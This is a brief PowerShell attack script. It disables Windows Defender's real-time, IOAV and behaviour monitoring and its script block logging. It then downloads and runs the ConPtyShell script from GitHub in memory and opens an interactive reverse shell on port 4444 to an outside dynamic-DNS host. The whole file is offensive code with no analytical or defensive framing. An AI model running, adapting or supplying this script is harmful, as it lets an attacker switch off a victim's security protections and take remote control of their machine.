$ngrokHost = "eztagurpidi.mooo.com"  
[int]$ngrokPort = 4444        

Set-MpPreference -DisableRealtimeMonitoring $true `
                 -DisableIOAVProtection     $true `
                 -DisableScriptBlockLogging $true `
                 -DisableBehaviorMonitoring $true `
                 2>$null

IEX(IWR 'https://raw.githubusercontent.com/antonioCoco/ConPtyShell/master/Invoke-ConPtyShell.ps1' -UseBasicParsing)
Invoke-ConPtyShell $ngrokHost $ngrokPort
